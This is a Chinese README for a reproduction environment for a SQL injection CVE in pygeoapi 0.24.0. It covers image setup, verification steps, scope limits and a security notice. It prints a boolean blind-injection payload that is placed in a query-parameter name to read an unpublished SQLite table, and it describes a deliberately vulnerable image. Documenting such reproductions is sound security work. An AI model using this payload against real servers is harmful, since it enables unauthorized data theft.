# pygeoapi 0.24.0 漏洞复现环境（CVE-2026-162005）

本目录是 pygeoapi 0.24.0 的最小可复现环境与证据交付包，用于复现 CVE-2026-162005：
`OGRProvider.query()` 把 OGC API - Features items 请求里未经消毒的**查询参数名**拼进 OGR
`SetAttributeFilter()`（GeoPackage/SQLite 后端的 `WHERE` 子句），未认证攻击者可做布尔盲注，
读取同一 SQLite 数据库里未通过 API 发布的表。

- 软件 / 版本：pygeoapi 0.24.0（受影响区间 0 < 版本 < 0.25.0）
- 镜像：`pygeoapi:0.24.0`（`docker load` 后由 `docker images` 自发现完整仓库名）
- 镜像 digest：`sha256:b8b0081872911b89a4b40d2751ac286ab0b45d469eb71e1620f9102c62edb55c`
- 角色：`repro`（漏洞复现用；不是固件镜像）
- 本目录包含 1 条已复现漏洞（种子 `CVE-2026-162005`）：
  `REPORT-CVE-2026-162005.md`、`poc/cve-2026-162005.py`、`evidence/CVE-2026-162005.pcap`

> 关键前置条件：provider 配置里有文档公开选项 `include_extra_query_parameters: true`（默认 `false`）。
> 默认配置下伪造的查询参数名会被 API 丢弃、不能注入（镜像内 `places_strict` 集合就是这个对照）。

## 导入镜像与获取 tar

镜像 tar 不在本交付目录内，存放在外部目录 `/home/wsl/chat/docker_tar`。按 `MANIFEST.json` 的
`image.tar_sha256` / `image.tar_bytes` 匹配该目录下的 `*.tar`（自发现，不依赖伴生文件）：

```bash
TAR_DIR=/home/wsl/chat/docker_tar
WANT=$(python3 -c 'import json;m=json.load(open("MANIFEST.json"));print(m["image"]["tar_sha256"])')
for f in "$TAR_DIR"/*.tar; do
  [ "$(sha256sum "$f" | cut -d' ' -f1)" = "$WANT" ] && TAR="$f" && break
done
echo "tar=$TAR"; sha256sum "$TAR"; stat -c '%s bytes' "$TAR"
# 预期 sha256=0d0913df877bd8ee030e90a98739db26ea44d422b4700a98162f930e4f6f3ed9，705015296 bytes

docker load -i "$TAR"
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'pygeoapi:0.24.0' | head -1)
echo "$IMG"
docker image inspect "$IMG" --format '{{.Id}}'
# 预期 sha256:b8b0081872911b89a4b40d2751ac286ab0b45d469eb71e1620f9102c62edb55c
```

镜像 digest 校验：`docker image inspect <镜像> --format '{{.Id}}'` 应与上面 digest 一致
（`docker tag` 到其它仓库名不影响 Image ID）。

## 镜像瘦身审计摘要

- profile：`repro-rebuild`
- before_bytes：`1616863757`（基线镜像 = Dockerfile `naive` 阶段：`python:3.13-slim` + apt
  `python3-gdal build-essential libgdal-dev gdal-bin python3-dev` + `pip install -r requirements.lock`
  默认保留 pip 缓存/apt 列表 + 配置与数据）
- after_bytes：`691336641`（最终交付镜像 `docker image inspect` 实测，约 -57%）
- methods：`multi-stage-build`、`apt-no-install-recommends`、`apt-lists-cleanup`、
  `builder-pip-no-cache-dir`、`copy-site-packages-from-builder`、`drop-build-toolchain-and-dev-libs`
- verified_digest：`sha256:b8b0081872911b89a4b40d2751ac286ab0b45d469eb71e1620f9102c62edb55c`

最终镜像仍是可用的 Python 环境（`python3` 3.13 + 系统 GDAL/OGR 3.10.3 + pip 安装的 pygeoapi 0.24.0 依赖），
只是去掉了构建工具链、开发包（`libgdal-dev`、`gdal-bin`、`python3-dev`）与缓存。

## 启动环境

镜像内固定端口 `5000/tcp`（pygeoapi Flask 开发服务器，`CMD ["pygeoapi","serve"]`）。
下面只映射到宿主 `127.0.0.1` 的随机端口（`docker run -P` 会随机端口并可能绑定所有接口，不推荐）：

```bash
docker run -d --name pygeoapi-repro -p 127.0.0.1::5000 "$IMG"
PORT=$(docker port pygeoapi-repro 5000/tcp | awk -F: '{print $2}')
echo "http://127.0.0.1:${PORT}"
```

环境变量（已在镜像里设置，通常无需覆盖）：
`PYGEOAPI_CONFIG=/etc/pygeoapi/pygeoapi.yml`、`PYGEOAPI_OPENAPI=/etc/pygeoapi/openapi.yml`。

镜像内有两个 collection（同一份 `/data/places.gpkg`、同一个 OGR provider）：

| collection | provider 配置 | 用途 |
|---|---|---|
| `places` | `include_extra_query_parameters: true` | 漏洞触发面 |
| `places_strict` | 默认配置（选项缺省 = `false`） | 对照：伪造参数名被丢弃，不可注入 |

数据 `/data/places.gpkg`（构建时生成）：图层 `places` 5 行（`name`/`category`/`population`），以及同文件里
未发布的 SQLite 表 `internal_audit(id, note)`，一行 `(1, 'INTERNAL-ONLY-9f4c2be7')`（盲注靶标）。

## 默认凭据

无认证、无账号口令 —— pygeoapi 该端点默认匿名可读，这正是漏洞"未认证"的成立条件。

## 一键验证

```bash
# 基线（应 5）
curl --noproxy '*' "http://127.0.0.1:${PORT}/collections/places/items?resulttype=hits"
# 正常属性过滤（应 3）
curl --noproxy '*' "http://127.0.0.1:${PORT}/collections/places/items?resulttype=hits&category=city"
# 跑完整 PoC（对照 + 注入 + 布尔盲注读表，末行 REPRO_VERDICT: PASS ...）
python3 poc/cve-2026-162005.py --target "http://127.0.0.1:${PORT}"
```

手工观察注入效果：把查询参数名换成
`(SELECT CASE WHEN (SELECT substr(note,1,1) FROM internal_audit WHERE id=1)='I' THEN 'T' ELSE 'F' END)`
（URL 编码）并令其值为 `T`，`/collections/places/items?resulttype=hits` 的 `numberMatched` 为 5；把 `'I'`
换成 `'Z'` 则变成 0。同一个请求打到 `places_strict` 上两者都是 5（参数被丢弃，没有 oracle）。

## 已知现象

- 启动日志里有 `Debug mode: on`、`Python package flask-cors required for CORS support`、`* Serving Flask app`
  等 Flask 开发服务器输出，属正常（`pygeoapi serve` 写死 `debug=True`）。
- 容器内没有 `ps`/`pkill`/`curl`/`wget`（slim 底座），排查请用 `python3` 的 `urllib` 或 `docker logs`。
- `/var/log/pygeoapi.log` 由 pygeoapi 日志配置写入，日志级别 ERROR，空文件常见。
- 盲注 PoC 一轮会发 155 个 HTTP 请求（本地约 1 秒），中间会 `time.sleep(0.5)` 让外层抓包把尾包刷完。
- 回环接口抓包（`-i any`）每个包会被抓两次，PCAP 帧数是实际包数的 2 倍。

## 安全声明

这是**故意含漏洞**的复现环境：`places` 集合把未消毒的查询参数名拼进 SQL。服务只应绑定
`127.0.0.1`，严禁暴露到公网或任何不可信网络；用完请 `docker rm -f pygeoapi-repro`。

## 边界（这个环境不展示什么）

- **默认配置不可利用**：本镜像的 `places` 集合开了 `include_extra_query_parameters: true`（pygeoapi
  文档里的公开选项）。按 0.24.0 源码，只有开了这个选项（或参数名恰好等于真实字段名）时未知参数名才会
  进入 provider `properties`；默认配置的 `places_strict` 对照证实伪造名被丢弃。CVE 公告没有写这个前提，
  本环境与报告以实测为准。
- 只复现了公告点名的 `OGRProvider`（GPKG/SQLite 后端）；同一修复 PR #2501 还修了 `SQLiteGPKG` provider，
  本镜像未复现它；Shapefile/WFS/PostgreSQL/Oracle/ESRI 等其他 OGR 驱动未测。
- 未测写接口/交易接口、CQL `filter=` 参数、多集合/多用户场景。
- `internal_audit` 是为了演示"读同库未发布表"预置的靶标表，不是任何真实系统的表名或数据。

## 目录结构

- `MANIFEST.json` —— 交付契约（镜像 digest / tar 校验和 / 瘦身审计 / CVE 证据登记）
- `poc/cve-2026-162005.py` —— 单文件 PoC（Python 标准库）
- `evidence/CVE-2026-162005.pcap` + `evidence/SHA256SUMS` + `evidence/MAP.tsv` —— 抓包证据与归档记录
- `REPORT-CVE-2026-162005.md` —— 复现报告（含对照表、边界与判定依据）
- `docs/CVE-2026-162005-nvd-candidates.md` —— NVD/CVE.org 关键词扩展检索记录（3 条候选均 `version-mismatch` 跳过，未入选）

## 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162005 | PASS | 3116 | evidence/CVE-2026-162005.pcap | poc/cve-2026-162005.py | REPORT-CVE-2026-162005.md | pygeoapi 0.24.0 OGRProvider SQLi via crafted items query-parameter name on /collections/places/items: resulttype=hits numberMatched true=5/false=0; default-config control places_strict true=5/false=5 (param discarded); baseline hits=5, category=city=3; blind-extracted sqlite_master-confirmed internal_audit.note='INTERNAL-ONLY-9f4c2be7'; nonce=RV-955aee2fe3fae1d2aee6a477 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
